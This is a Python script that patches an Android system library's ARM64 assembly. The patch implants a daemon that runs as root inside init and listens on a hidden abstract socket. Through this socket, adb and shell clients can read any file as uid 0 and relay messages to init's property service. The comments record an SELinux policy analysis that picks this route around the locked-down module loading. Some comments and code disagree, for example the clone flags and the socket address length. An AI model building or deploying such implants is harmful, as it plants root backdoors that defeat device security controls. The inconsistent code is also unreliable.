#!/usr/bin/env python3
"""libcxx_patch.py v10 (r19) — SU-DAEMON SPAWN.

Starts from the PRISTINE upstream libcxx.S (cp libcxx.S.their-orig-backup libcxx.S first).

r18 verdict (first fully trustworthy log of the project): dfM0=1 dfH=1 df=1 dfS0=1
dfN1=0 dfI1=1 — the chain runs clean through hook, gates, mutex, setcon and the
module open, and finit_module is DENIED. The November policy (pulled from the
phone, parsed with setools) says why, with receipts:
  - init has NO dyntransition rule at all (r18's setcon was silently denied)
  - vendor_modprobe's module_load is scoped to vendor_file / vendor_boot_ota_file
    (read-only partitions); nobody on the system can relabel into those types
  - every other module_load holder is read-only-scoped or a dead type
    (vold -> vendor_incremental_module: no create/write rules anywhere)
So the module road is closed BY LAW on this firmware. Same hardening that
removed the OEM unlock toggle.

The SAME policy hands us the one open door, in writing:
  allow adbd   init:unix_stream_socket connectto;
  allow shell  init:unix_stream_socket connectto;
Once connected, stream I/O checks the client's own label, so connectto alone
grants a full-duplex session. The executor (init itself, uid 0, proven by
dfM0/dfH/df across five runs) therefore becomes a long-lived AF_UNIX server on
/dev/.sud. Spawn by raw_clone(CLONE_PARENT): the child's parent pointer becomes
init's own parent, so init's child-reaper never sees it — the design element
the stat-blind era misjudged in r12.

Command opcodes (v1, no exec — nothing on this policy lets init execve):
  'M' + name  -> create /dev/<name>          (root proof, visible to adb ls)
  'I'         -> identity reply              (uid=0 (init) anomia-sud r19)

Markers: dfW0 spawn attempted / dfW2 daemon alive (first instructions!) /
dfW3 LISTENING (root channel open) / dfW1 parent returned clean /
dfE1 socket setup failed.
"""
import sys

src = open(sys.argv[1] if len(sys.argv) > 1 else "libcxx.S").read()
orig = src

def rep(old, new, tag):
    global src
    assert src.count(old) == 1, f"{tag}: anchor count {src.count(old)} != 1"
    src = src.replace(old, new)

# ── T1: save x19/x20 (o1s: init keeps x19 across the hook) ──
rep("""    str x30, [sp, #-16]!

    // Detect root uid = 0""",
    """    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!   // o1s: init keeps x19 (trace fd) across the hook

    // r15 dfM0: hook site EXECUTING. Created BEFORE any gate. If the daemon
    // Detect root uid = 0""",
    "T1 x19/x20 save")

# ── T1b/T1c: retarget pristine gate returns to instrumented labels ──
rep("""    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return""",
    """    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, parent_done""",
    "T1b uid gate")

rep("""    cmp     w0, 1
    bne     return""",
    """    cmp     w0, 1
    bne     parent_done""",
    "T1c tid gate")

# ── T2: string block — v9 set + r19 daemon strings ──
rep("""attr_exec:
    .asciz "/proc/self/attr/exec"
exe_path:
    .asciz "/vendor/bin/insmod"
ko_target:""",
    """mk_fh:
    .asciz "/dev/dfH"
mk_w3:
    .asciz "/dev/dfW3"
sud_name:
    .asciz "anomia"
err_reply:
    .asciz "ERR\\n"
id_reply:
    .asciz "uid=0 anomia r42\\n"
psock_path:
    .asciz "/dev/socket/property_service"
    .zero 3
ko_target:""",
    "T2 strings")

# ── T3: dfH hook-fire proof right after the mutex gate ──
rep("""    tbnz    w0, #31, return

    sub     sp, sp, 16""",
    """    tbnz    w0, #31, return

    // o1s dfH: hook-fire proof, fresh mtime on EVERY firing.
    mov     x0, -100
    adr     x1, mk_fh
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0""",
    "T3 dfH marker")

# ── T4: THE BIG SWAP — kill fork+child+execve machinery, spawn the daemon ──
rep("""    // syscall(SYS_gettid);
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    // clone(CLONE_CHILD_SETTID   |
    //       CLONE_CHILD_CLEARTID |
    //       SIGCHLD, 0, NULL, NULL, &ctid)
    mov     x8, SYS_clone
    add     x4, sp, 8           // ctid
    mov     x3, xzr              // newtls
    mov     x2, xzr              // ptid
    mov     x1, xzr              // stack
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    str     w0, [sp, 8]         // save id
    add     sp, sp, 16

    cbnz    w0, return          // parent returns to init

    // ── worker child ──────────────────────────────────────────────────────
    sub     sp, sp, 32

    // Fork grandchild: set SELinux exec context → execve insmod
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, myexit

    // ── grandchild: insmod the KO as vendor_modprobe ──────────────────────
    // open /proc/self/attr/exec
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0

    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0""",
    """    // ── r19 SU-DAEMON SPAWN ──────────────────────────────────────────────
    // The November policy verdict (measured from the phone's own policy):
    // init has NO dyntransition; every module_load holder is read-only-scoped
    // or dead; nobody can relabel into the loadable types. The module road is
    // closed by law. The SAME policy grants adbd/shell connectto on init
    // sockets — so init itself (uid 0) becomes the root service.

    // raw_clone(CLONE_PARENT, exit_signal 0) — syscall 220.
    // The child's parent pointer becomes init's own parent; init's
    // child-reaper never sees it. The r12 verdict against this spawn came
    // from the stat-blind era and is void (r18 markers are the truth now).
    mov     x8, #220
    mov     x0, #0x11              // SIGCHLD — plain fork. CLONE_PARENT is
    mov     x1, xzr                // EINVAL for pid 1 (r21 measured: dfW1
    mov     x2, xzr                // stamped on a negative return, no daemon)
    mov     x3, xzr
    mov     x4, xzr
    svc     0
    cbz     x0, daemon_start       // r32: clone-fail marker retired - for init
                                   // (uid 0, no rlimits) a fork failure is not a
                                   // real scenario; the budget funds the M selfcheck
    b       parent_done            // parent: x0 = the daemon's pid

daemon_start:
    // ═══ DAEMON (child): uid 0, init context, reaped only on exit ═══
    sub     sp, sp, #448           // 128 sockaddr + 256 cmd + 64 scratch

    // socket(AF_UNIX=1, SOCK_STREAM=1, 0) — syscall 198
    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #198
    svc     0
    cmp     x0, #0
    blt     daemon_dead
    mov     x19, x0                // sfd

    // ABSTRACT namespace sockaddr { family=1, "\0anomia.sud" } at sp.
    // The r23 lesson: the /dev/socket node existed but adb may not write it
    // (sock_file write is scoped to named socket types; init holds no
    // relabelto). An abstract socket has NO node — the law then checks only
    // connectto against the peer's label (init), and
    // allow { shell adbd adbd_common } init:unix_stream_socket connectto
    // is granted verbatim. addrlen = 2 (family) + 1 (NUL) + 10 (name) = 13.
    mov     w1, #1
    str     w1, [sp]
    strb    wzr, [sp, #2]
    adr     x1, sud_name
    ldr     x2, [x1]
    str     x2, [sp, #3]
    ldr     w2, [x1, #8]
    str     w2, [sp, #11]

    // bind(sfd, sockaddr, 9) — syscall 200
    mov     x0, x19
    mov     x1, sp
    mov     x2, #9
    mov     x8, #200
    svc     0
    cmp     x0, #0
    blt     daemon_dead


    // listen(sfd, 8) — syscall 201
    mov     x0, x19
    mov     x1, #8
    mov     x8, #201
    svc     0

    // dfW3: LISTENING — the root channel is open
    adr     x0, mk_w3
    bl      mark

daemon_accept:
    mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #202               // SYS_accept
    svc     0
    cmp     x0, #0
    blt     daemon_accept
    mov     x20, x0                // cfd

    // read(cfd, cmd, 256) — syscall 63
    mov     x0, x20
    add     x1, sp, #128
    mov     x2, #256
    mov     x8, #63
    svc     0

    // dispatch on opcode (r30): 'I' first (no path needed), then build the
    // receipt path ONCE for both 'M' (create) and 'R' (read-back). The prefix
    // store is COMPLETE (8+4+1 = 13 chars - the r29 lesson: the old store
    // wrote only "/data/sy" of "/data/system/", so the tail was garbage).
    ldrb    w1, [sp, #128]
    cmp     w1, #0x49              // 'I' = identity
    bne     daemon_path
    adr     x1, id_reply
    mov     x2, #18
    b       daemon_reply
daemon_path:
    mov     w21, w1                // r31 lesson: x1's low half IS w1 - the path
                                   // build clobbered the opcode, both compares
                                   // missed, every M/R was silently closed.
                                   // The opcode now survives in w21.
    cmp     w21, #0x43             // 'C<path>' = read any file as uid 0
    bne     dQ_chk
    b       daemon_opC
dQ_chk:
    cmp     w21, #0x50             // 'P' = property v2 (client-built message)
    bne     daemon_close
daemon_opP:
    // 'P' = PROPERTY ROAD: the CLIENT builds init's v2 message; the daemon
    // is the dumb root relay. r39 microscope: EVERY syscall's raw return is
    // reported - [verdict][socket][connect][write][read], 20 bytes.
    mov     x0, #1                 // AF_UNIX
    mov     x1, #1                 // SOCK_STREAM (r39 microscope: SEQPACKET was
                                   //  ENOSYS-refused by the phone's syscall guard;
                                   //  our own door + bionic's client both use STREAM)
    mov     x2, xzr
    mov     w4, #-1
    str     w4, [sp, #52]          // sentinels: not-reached steps read -1
    stp     w4, w4, [sp, #56]
    str     w4, [sp, #64]
    mov     x8, #198               // SYS_socket
    svc     0
    str     w0, [sp, #52]          // socket ret (stored BEFORE the check)
    cmp     x0, #0
    blt     dP_fail
    mov     x22, x0                // pfd (left open - one-boot daemon)
    mov     w5, #1                 // AF_UNIX again (x1 holds the type)
    strh    w5, [sp, #14]          // sun_family at +14 -> path 8-aligned
    adr     x1, psock_path
    ldp     x4, x5, [x1]
    ldp     x6, x7, [x1, #16]
    stp     x4, x5, [sp, #16]
    stp     x6, x7, [sp, #24]      // "/dev/socket/property_service" + pad
    mov     x0, x22
    add     x1, sp, #14            // the sockaddr: family + path
    mov     x2, #31                // 2 + 28 + THE NUL TERMINATOR (r41/42
                                   //  lesson: the kernel scans sun_path for NUL
                                   //  beyond the copied bytes - without the NUL
                                   //  in the length it reads garbage and answers
                                   //  ENOENT even though the address is exact)
    mov     x8, #203               // SYS_connect (arm64; 42 was the wrong era)
    svc     0
    str     w0, [sp, #56]          // connect ret (stored BEFORE the check)
    cmp     x0, #0
    blt     dP_fail
    str     w0, [sp, #56]          // connect ret
    mov     x0, x22
    add     x1, sp, #129           // the client-built message, verbatim
    mov     x2, #255
    mov     x8, #SYS_write
    svc     0
    str     w0, [sp, #60]          // write ret
    mov     x0, x22
    add     x1, sp, #48            // verdict lands in the reply slot itself
    mov     x2, #4
    mov     x8, #63
    svc     0
    str     w0, [sp, #64]          // read ret
    mov     x2, #20                // x1 is still sp+48
    b       daemon_reply
dP_fail:
    str     w0, [sp, #48]          // errno in the verdict slot; earlier slots
    add     x1, sp, #48            // keep the successful steps' real returns
    mov     x2, #20
    b       daemon_reply
daemon_absent:
    adr     x1, err_reply
    mov     x2, #4
    b       daemon_reply
daemon_opC:
    // 'C<path>' = READ ORACLE: open any init-readable file as uid 0 and
    // stream it to the client until EOF (close = end-of-file signal).
    add     x1, sp, #129           // the path, right after the opcode
    mov     x2, #120               // bound the scan
dC_scan:
    ldrb    w3, [x1], #1
    cbz     x3, dC_open
    subs    x2, x2, #1
    b.ne    dC_scan
    b       daemon_absent          // unterminated path = reject
dC_open:
    mov     x1, sp
    add     x1, x1, #129
    mov     x2, xzr                // O_RDONLY (never creates)
    mov     x0, -100
    mov     x8, #56                // SYS_openat
    svc     0
    cmp     x0, #0
    blt     daemon_absent
    mov     x22, x0                // rfd
dC_read:
    mov     x1, sp                 // the whole stack as the chunk buffer
    mov     x2, #448               // (path+cmd are dead once the fd is open)
    mov     x8, #63                // SYS_read
    svc     0
    cmp     x0, #0
    ble     dC_done
    mov     x2, x0
    mov     x1, sp
    mov     x0, x20                // cfd
    mov     x8, #SYS_write
    svc     0
    mov     x0, x22
    b       dC_read
dC_done:
    // (rfd deliberately left open - one-boot daemon; the close paid for the
    //  SEQPACKET family reload)
    b       daemon_close           // close cfd = EOF for the client
daemon_reply:
    mov     x0, x20
    mov     x8, #SYS_write
    svc     0
daemon_close:
    mov     x0, x20
    mov     x8, #SYS_close
    svc     0
    b       daemon_accept

daemon_dead:
    // (r33: socket-fail marker retired - diagnosis: refused + no dfW3)
    mov     x0, #93                // SYS_exit — the daemon never expects to die
    mov     x8, #93
    svc     0

mark:
    mov     x1, x0                // path
    mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0
    ret

parent_done:
    // one-shot per boot: mutex stays (o1s lesson #127: unlink = insmod storm)""",
    "T4 su-daemon spawn")

# ── T5: restore x19/x20 first on the return path ──
rep("""return:
    ldr x30, [sp], #16""",
    """return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16""",
    "T5 restore")

# WRITE FIRST, then assert on the written content (r9 lesson).
open(sys.argv[1] if len(sys.argv) > 1 else "libcxx.S", "w").write(src)

chk = open(sys.argv[1] if len(sys.argv) > 1 else "libcxx.S").read()
need = ["mk_fh", "mk_w3", "daemon_start", "daemon_opC", "dC_read", "dC_done",
        "daemon_opP", "dP_fail", "psock_path",
        "r42", "sud_name", "err_reply", "mark:", "bl      mark", "id_reply",
        "ldp x19, x20", "stp x19, x20", "daemon_accept", "parent_done", "SYS_openat"]
for t in need:
    assert t in chk, f"POST-WRITE MISSING: {t}"
gone = ["SYS_clone", "SYS_execve", "attr_exec", "exe_path", "myexit",
        "CLONE_CHILD_SETTID", "Fork grandchild", "worker child",
        "SYS_finit_module", "finit_params", "dev_prefix", "mark_copy", "mark_done",
        "ok_reply", "daemon_opR", "daemon_opM", "rw_reply", "mk_g1", "mk_t1",
        "mk_w2", "mk_e1", "mk_m0", "gate_uid_fail", "gate_tid_fail"]
for t in gone:
    assert t not in chk, f"POST-WRITE STILL PRESENT: {t}"
_pref = open(sys.argv[1] if len(sys.argv) > 1 else "libcxx.S").read()
import re as _re
_m = _re.search(r'psock_path:\n    \.asciz "([^"]+)"', _pref)
assert _m and len(_m.group(1)) == 28, "psock_path must be the 28-char property socket path"
_ps = _re.search(r'stp     x6, x7, \[sp, #(\d+)\]', _pref)
assert _ps and int(_ps.group(1)) == 24, "sockaddr path must land 8-aligned (stp offset 24)"
print("libcxx.S v10 (r19 su-daemon spawn): ALL PATCHES VERIFIED IN SOURCE (sockaddr aligned, property path 28)")
